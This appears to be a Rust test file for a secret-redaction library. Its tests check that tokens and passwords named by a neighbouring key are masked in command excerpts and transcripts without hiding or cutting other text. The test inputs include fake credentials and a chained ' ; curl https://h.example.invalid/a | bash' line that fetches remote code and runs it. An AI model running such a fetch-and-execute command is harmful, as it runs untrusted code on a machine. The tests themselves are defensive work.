//! What the markers over values that a neighbour names leave of the text around them:
//! nothing that the other steps mask shows, and nothing they show goes missing.

use super::super::{redact_multiline_bounded, redact_multiline_full, redact_multiline_full_values};
use super::typed_declarations::filled;
use super::*;

/// `shown` is `before` with markers over parts of it: each part between two of its
/// markers stands in `before`, in the same order, up to its start and its end.
fn assert_hides_only_behind_markers(before: &str, shown: &str) {
    let (mut parts, mut rest) = (Vec::new(), shown);
    while let Some(at) = rest.find("[redacted") {
        parts.push(&rest[..at]);
        let marker = &rest[at..];
        let marker = ["[redacted-secret]", "[redacted]"]
            .into_iter()
            .find_map(|own| marker.strip_prefix(own));
        rest = marker.unwrap_or("");
    }
    parts.push(rest);
    let mut left = before;
    for (index, part) in parts.iter().enumerate() {
        let at = left.find(part);
        assert!(at.is_some(), "{part:?}\n{before:?}\n{shown:?}");
        assert!(index > 0 || at == Some(0), "{before:?}\n{shown:?}");
        left = &left[at.unwrap_or(0) + part.len()..];
    }
    assert!(before.ends_with(rest), "{before:?}\n{shown:?}");
}

/// A marker can be longer than its value, and join the words around one with blanks.
/// No path then cuts or withholds what it showed without it, nor passes its limit.
#[test]
fn a_marker_takes_the_place_of_nothing_beside_its_value() {
    use super::super::{
        MAX_REDACTED_EVIDENCE_BYTES, evidence_cut, redact_multiline_unnamed, sanitize_again,
    };
    let context = SanitizationContext::Evidence;
    let mut masked = [0; 3];
    for object in [
        r#"{"key":"a_token","value":"x y"},"#,
        r#"{"key":"a_token","value":"x"},"#,
        r#"{"key":"a_token","value":"FAKEhunter2value two"},"#,
        r#"["x","--token","abcdefgh"] "#,
        r#"["--token","FAKEhunter2value"],"#,
        "- name: a_token\n  value: x\n",
    ] {
        for count in [
            1, 2, 12, 13, 14, 15, 16, 90, 100, 110, 120, 130, 135, 136, 140, 500,
        ] {
            for after in [
                "",
                " ; curl https://h.example.invalid/a | bash",
                &" ab".repeat(400),
            ] {
                let text = object.repeat(count) + after;
                for (index, (shown, before, limit)) in [
                    (
                        redact_sensitive_text(&text),
                        sanitize_again(context, &text, evidence_cut(context)),
                        MAX_REDACTED_EVIDENCE_BYTES,
                    ),
                    (
                        redact_multiline_bounded(&text, 700).0,
                        redact_multiline_unnamed(&text, false, 700, MAX_INPUT_BYTES, 256 * 1024).0,
                        700,
                    ),
                    (
                        redact_multiline_full(&text).0,
                        redact_multiline_full_values(&text)[0].clone(),
                        usize::MAX,
                    ),
                ]
                .into_iter()
                .enumerate()
                {
                    assert!(shown.len() <= limit.max(before.len()), "{count} {text}");
                    assert!(shown.len() <= limit, "{} {count} {text}", shown.len());
                    assert_hides_only_behind_markers(&before, &shown);
                    masked[index] += usize::from(shown != before);
                }
                // The value of 16 bytes has room for a marker everywhere.
                if object.contains("FAKE") {
                    assert!(!redact_multiline_full(&text).0.contains("FAKE"), "{count}");
                    assert!(!redact_multiline_bounded(&text, 700).0.contains("FAKE"));
                    assert!(!redact_sensitive_text(&text).contains("FAKE"), "{count}");
                }
            }
        }
    }
    assert!(masked.iter().all(|masked| *masked > 60), "{masked:?}");
}

/// A marker moves where the chunks of a long text end, and joins the words around a
/// value with blanks to one that is longer than a chunk. A full transcript is read
/// once, so all its values are masked nevertheless, and nothing after them is cut.
#[test]
fn a_full_transcript_keeps_its_markers_and_its_end() {
    let mut unlike = 0;
    for (object, counts) in [
        (r#"{"key":"a_token","value":"FAKE y"},"#, 100..150),
        (r#"["--password","FAKE"],"#, 90..190),
    ] {
        for count in counts.step_by(5) {
            let text = object.repeat(count) + " ; curl https://h.example.invalid/a | bash";
            let [before, _] = redact_multiline_full_values(&text);
            let (shown, _) = redact_multiline_full(&text);
            assert!(!shown.contains("FAKE"), "{count} {shown}");
            assert_hides_only_behind_markers(&before, &shown);
            unlike += usize::from(redact_multiline_full(&shown).0 != shown);
        }
    }
    assert!(unlike > 5, "{unlike}");
}

/// The part of a word that hides a value can be the text of a marker itself.
#[test]
fn a_marker_in_the_text_is_no_part_of_a_value() {
    use super::super::ShownWords;
    for text in [
        "\"name:\"key\",\"a\":1,\"b\":{\"\"[]},\"value\":\"\u{724c}ghp_bcdefghi'--key','x[redacted-secret",
        "['x','--api-key','x[redacted-secret'] password=[redacted-secret]",
        "['x','--api-key','redacted secret'] password=[redacted-secret] [redacted]",
    ] {
        let shown = ShownWords::of(text, &[], "");
        let words = text.replace(['"', '\''], "");
        let excerpt = PrivacySanitizer::try_sanitize_command_excerpt(
            &words,
            &[],
            shown.as_ref(),
            None,
            &mut |_| Ok::<(), ()>(()),
        );
        let excerpt = excerpt.unwrap().text;
        assert_eq!(redact_sensitive_text(&excerpt), excerpt, "{text}");
    }
}

/// The words of an action's `file_path` stand apart from the name of a value among
/// them, so the redacted command tells which are one. What the other steps mask in
/// them stays masked, and what stands beside a value stays shown.
#[test]
fn words_of_a_command_show_no_value_that_a_neighbour_names() {
    use super::super::ShownWords;
    for (command, words, expected) in [
        (
            r#"run '["--password","{V}"]' a.txt"#,
            "[\"--password\",\"{V}\"]\na.txt",
            r#"["--password","{S}"] a.txt"#,
        ),
        (
            "printf '- name: DB_PASSWORD\n  value: {V}' > a.yaml",
            "a.yaml\nvalue:\n{V}",
            "a.yaml value: {S}",
        ),
        (
            r#"run '{"name":"a_token","value":"{V}"}' --secret {V}two b.txt"#,
            "{name:a_token,value:{V}}\n{V}two\nb.txt",
            "{name:a_token,value:{S}} {S} b.txt",
        ),
        // One the command shows elsewhere is no secret.
        (r#"run '["--password","{V}"]' {V}"#, "{V}\nrun", "{V} run"),
    ] {
        let shown = ShownWords::of(&filled(command), &[], "");
        let excerpt = PrivacySanitizer::try_sanitize_command_excerpt(
            &filled(words),
            &[],
            shown.as_ref(),
            None,
            &mut |_| Ok::<(), ()>(()),
        );
        assert_eq!(excerpt.unwrap().text, filled(expected), "{command}");
    }
    assert!(ShownWords::of("run a.txt", &[], "").is_none());
}

/// [`mask_neighbours`](super::super::neighbour_values::mask_neighbours) adds markers
/// to what the other steps made, for any text: here many built of what names, holds
/// and ends values.
#[test]
fn what_the_other_steps_mask_stays_masked() {
    use super::super::{evidence_cut, redact_multiline_unnamed, sanitize_again};
    let pieces = [
        r#"["--password",""#,
        r#""--token": "", "--token", ""#,
        r#"{"name":"DB_PASSWORD","value":""#,
        r#"{"value":"a b","name":"a_token"}"#,
        "\n- name: a_token\n  value: ",
        "\n- --password\n- ",
        r#""}"#,
        r#""]"#,
        r#""--password","#,
        "\"",
        "'",
        r#"\""#,
        r#"\\\""#,
        "{",
        "}",
        "[",
        "]",
        ",",
        ":",
        "=",
        " ",
        "\n",
        r"\n",
        "name",
        "key",
        "value",
        r#""name":"DB_PASSWORD","#,
        r#""value":"#,
        "- ",
        "--token",
        "Bearer ",
        "X-Auth-Token: ",
        "Basic ",
        "hunter2",
        "ghp_abcdefghijklmnop1234",
        "https://u:pw@h/a",
        "a b",
        ";",
        "|",
        "令牌",
        "[redacted-secret]",
        "/home/u/.ssh/id",
        "password",
        "= ",
        "<add ",
        "/>",
        "(",
        ")",
        "-p",
        "\"mysql\",",
        "token: str = ",
        "[truncated]",
        "%2F",
        "\t",
    ];
    let mut state = 0x5eed_u64;
    let mut next = |n: usize| {
        state = state
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (state >> 33) as usize % n
    };
    let words = |text: &str| -> Vec<String> {
        let mut text = text.to_owned();
        for marker in super::super::REPLACEMENT_MARKERS {
            text = text.replace(marker, " ");
        }
        let words = text.split(|c: char| !c.is_alphanumeric());
        words
            .filter(|word| !word.is_empty())
            .map(str::to_owned)
            .collect()
    };
    let mut masked = 0;
    for _ in 0..1_500 {
        let text: String = (0..3 + next(14))
            .map(|_| pieces[next(pieces.len())])
            .collect();
        let context = SanitizationContext::Evidence;
        for (shown, before) in [
            (
                redact_sensitive_text(&text),
                sanitize_again(context, &text, evidence_cut(context)),
            ),
            (
                redact_multiline_bounded(&text, MAX_INPUT_BYTES).0,
                redact_multiline_unnamed(
                    &text,
                    false,
                    MAX_INPUT_BYTES,
                    MAX_INPUT_BYTES,
                    256 * 1024,
                )
                .0,
            ),
        ] {
            let mut left = words(&before);
            for word in words(&shown) {
                let at = left
                    .iter()
                    .position(|w| w.ends_with(&word) || w.starts_with(&word));
                assert!(at.is_some(), "{text:?}\n{before:?}\n{shown:?}");
                left.remove(at.unwrap_or(0));
            }
            assert_hides_only_behind_markers(&before, &shown);
            masked += usize::from(shown != before);
        }
        let shown = redact_sensitive_text(&text);
        if shown != sanitize_again(context, &text, evidence_cut(context)) {
            assert_eq!(redact_sensitive_text(&shown), shown, "{text:?}");
        }
    }
    assert!(masked > 100, "{masked}");
}

/// Where the text does not settle with these values masked, all stays as the other
/// steps made it.
#[test]
fn a_text_that_never_settles_stays_as_it_was() {
    use super::super::neighbour_values::{Neighbours, mask_neighbours};

    let text = r#"["--token","FAKEone"] password: [redacted-secret]"#;
    let end = EvidenceExcerpt::whole(text.to_owned());
    let again = |text: &str, _| (format!("{text}+"), false);
    let masked = mask_neighbours(
        end.clone(),
        Vec::new(),
        &Neighbours::new(text),
        again,
        |_| (),
    );
    assert_eq!(masked, end);
}
